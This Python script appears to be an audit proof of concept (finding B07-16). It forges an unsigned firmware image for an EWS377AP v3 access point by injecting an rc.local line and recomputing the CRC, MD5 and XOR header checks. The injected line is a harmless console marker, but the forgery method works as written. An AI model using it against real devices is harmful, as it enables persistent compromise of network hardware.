#!/usr/bin/env python3
"""Build an attacker-modified EWS377AP v3 firmware that satisfies every device-side check (B07-16).

Prerequisites (paths given on the command line, all produced by unpacking the vendor image):
  - original vendor .bin
  - decoded FIT payload            (senaofw.py decode)
  - main UBI image                 ('ubi' FIT image data, 25,559,040 bytes)
  - ubi_rootfs volume              (ubireader_extract_images output, SquashFS + UBI padding)
  - extracted rootfs tree          (unsquashfs output)
  - mksquashfs (squashfs-tools)

Steps:
 1. mksquashfs of the rootfs tree plus an injected /etc/rc.local line -> new SquashFS (xz, 256 KiB blocks)
 2. pad it with 0xFF to the size of the original ubi_rootfs volume and splice it LEB by LEB into the
    original UBI image (EC headers, volume table, kernel and rootfs_data volumes stay byte-identical)
 3. put the new UBI image back into the FIT payload and recompute its only integrity value (hash@1 crc32)
 4. re-wrap the payload with the Senao header (plain MD5 + byte-sum + fixed XOR keystream) via senaofw.py
 5. also emit a damaged control copy (one flipped payload byte, header MD5 left stale)
"""
import argparse
import hashlib
import os
import shutil
import struct
import subprocess
import sys
import zlib
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import senaofw  # noqa: E402

PEB, LEB_OFF_CANDIDATES = 131072, (4096, 2048, 1024, 512, 0)
MARKER = ('# B07-16 PoC: line injected by the attacker, image is not signed\n'
          'echo "B07-16 POC: attacker-modified firmware is running, uid=$(id -u), '
          'kernel=$(uname -r)" > /dev/console\n')


def build_squashfs(root, out, sqsh_tools, limit):
    """Try option sets (closest to the vendor image first) until the result fits into the original volume."""
    base = ['-comp', 'xz', '-b', '262144', '-no-xattrs', '-all-root', '-Xbcj', 'arm']
    presets = [                                   # first set that fits into the original volume wins
        base + ['-Xdict-size', '100%'],
        base + ['-no-fragments', '-Xdict-size', '100%'],
        base,
        base + ['-Xdict-size', '8M'],
    ]
    for opts in presets:
        if out.exists():
            out.unlink()
        cmd = [str(sqsh_tools / 'mksquashfs'), str(root), str(out), '-noappend', '-no-progress',
               '-processors', '1', '-mkfs-time', '0'] + opts      # one worker: bit-reproducible output
        r = subprocess.run(cmd, capture_output=True, text=True)
        print('$ mksquashfs <rootfs_poc> <ubi_rootfs.poc.sqsh> -noappend -processors 1 -mkfs-time 0',
              ' '.join(opts))
        if r.returncode != 0:
            print(r.stdout[-300:], r.stderr[-300:])
            continue
        size = out.stat().st_size
        print('mksquashfs exit %d, size %d (limit %d) -> %s' % (
            r.returncode, size, limit, 'fits' if size <= limit else 'too large'))
        if size <= limit:
            return opts
    sys.exit('no mksquashfs option set produced an image small enough for the original volume')


def splice_volume(ubi, vol, new_data):
    """Return ubi with the volume content replaced by new_data (len(new_data) <= len(vol))."""
    new_data = new_data.ljust(len(vol), b'\xff')
    peb_size = PEB
    for off in LEB_OFF_CANDIDATES:
        leb = peb_size - off
        nleb = len(vol) // leb
        if leb <= 0 or nleb == 0:
            continue
        first = vol[:leb]
        for peb0 in range(len(ubi) // peb_size - nleb + 1):
            pos = peb0 * peb_size + off
            if ubi[pos:pos + leb] != first:
                continue
            ok = all(ubi[(peb0 + i) * peb_size + off:(peb0 + i) * peb_size + peb_size]
                     == vol[i * leb:(i + 1) * leb] for i in range(1, nleb))
            if not ok:
                continue
            out = bytearray(ubi)
            changed = 0
            for i in range(nleb):
                pos = (peb0 + i) * peb_size + off
                chunk = new_data[i * leb:(i + 1) * leb]
                changed += out[pos:pos + len(chunk)] != chunk
                out[pos:pos + len(chunk)] = chunk
            print('volume located: first PEB %d, data offset %d in PEB, LEB %d, %d LEBs, tail %d bytes; '
                  '%d LEBs rewritten' % (peb0, off, leb, nleb, len(vol) % leb, changed))
            return bytes(out)
    sys.exit('could not locate the volume inside the UBI image')


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--orig', required=True, help='original vendor .bin')
    ap.add_argument('--payload', required=True, help='decoded FIT payload of the original')
    ap.add_argument('--ubi', required=True, help="'ubi' FIT image data of the original")
    ap.add_argument('--vol', required=True, help='extracted ubi_rootfs volume (SquashFS)')
    ap.add_argument('--rootfs', required=True, help='extracted rootfs tree')
    ap.add_argument('--work', required=True, help='scratch directory (copy of rootfs, new squashfs)')
    ap.add_argument('--out', required=True, help='output directory for the forged .bin files')
    ap.add_argument('--sqsh-tools', default=str(Path.home() / '.conda/envs/iotverify/bin'))
    a = ap.parse_args()

    work, out = Path(a.work), Path(a.out)
    out.mkdir(parents=True, exist_ok=True)
    work.mkdir(parents=True, exist_ok=True)
    orig = Path(a.orig).read_bytes()
    hdr, payload = senaofw.decode(orig)
    assert hashlib.md5(payload).hexdigest() == hdr['md5sum'], 'original image does not decode cleanly'

    # 1. modified rootfs -> new SquashFS
    root = work / 'rootfs_poc'
    if not root.exists():
        shutil.copytree(a.rootfs, root, symlinks=True)
    rc_local = root / 'etc/rc.local'
    text = rc_local.read_text()
    if 'B07-16 PoC' not in text:
        st = rc_local.stat()
        rc_local.write_text(text.replace('exit 0', MARKER + '\nexit 0'))
        os.utime(rc_local, (st.st_atime, st.st_mtime))   # keep the original timestamp: reproducible build
    new_sqsh = work / 'ubi_rootfs.poc.sqsh'
    vol = Path(a.vol).read_bytes()
    build_squashfs(root, new_sqsh, Path(a.sqsh_tools), len(vol))

    # 2. splice into the UBI image
    sq = new_sqsh.read_bytes()
    print('original compressor options block kept in superblock:',
          vol[96:98 + (struct.unpack_from('<H', vol, 96)[0] & 0x7fff)].hex(),
          '| new image:', sq[96:98 + (struct.unpack_from('<H', sq, 96)[0] & 0x7fff)].hex())
    used = struct.unpack_from('<Q', sq, 40)[0]
    print('new SquashFS bytes_used %d, original volume %d bytes' % (used, len(vol)))
    ubi = splice_volume(Path(a.ubi).read_bytes(), vol, sq)
    assert len(ubi) == len(Path(a.ubi).read_bytes())

    # 3. back into the FIT payload + recompute hash@1 (crc32) of the ubi image
    imgs = senaofw.fit_images(payload)
    node = [n for n, i in imgs.items() if i.get('description') == 'openwrt-ipq-ipq807x-ubi-root.img']
    assert len(node) == 1, node
    off, n = imgs[node[0]]['data']
    assert payload[off:off + n] == Path(a.ubi).read_bytes(), 'FIT ubi data differs from the extracted file'
    poc = bytearray(payload)
    poc[off:off + n] = ubi
    crc = zlib.crc32(bytes(poc[off:off + n]))
    hits = 0
    for nd, key, val, poff in senaofw.fit_walk(payload):
        if key == 'value' and nd == node[0] + '/hash@1' and len(val) == 4:
            print('%s value @%d %s -> %08x' % (nd, poff, val.hex(), crc))
            poc[poff:poff + 4] = struct.pack('>I', crc)
            hits += 1
    assert hits == 1
    poc = bytes(poc)

    # 4. Senao header: MD5 + byte-sum + XOR keystream
    forged = senaofw.encode(poc, orig)
    (out / 'EWS377APv3-PoC-unsigned.bin').write_bytes(forged)
    print('forged image  : %s  %d bytes  md5(payload)=%s  sha256=%s' % (
        out / 'EWS377APv3-PoC-unsigned.bin', len(forged), hashlib.md5(poc).hexdigest(),
        hashlib.sha256(forged).hexdigest()))
    diff = sum(x != y for x, y in zip(orig, forged))
    print('bytes differing from the vendor image: %d of %d' % (diff, len(orig)))

    # 5. damaged control copy: same forged image, one payload byte flipped after the header was computed
    bad = bytearray(forged)
    bad[len(forged) // 2] ^= 0x5a
    (out / 'EWS377APv3-PoC-corrupted.bin').write_bytes(bytes(bad))
    print('control image : %s  (1 byte flipped at 0x%x, header MD5 stale)' % (
        out / 'EWS377APv3-PoC-corrupted.bin', len(forged) // 2))


if __name__ == '__main__':
    main()
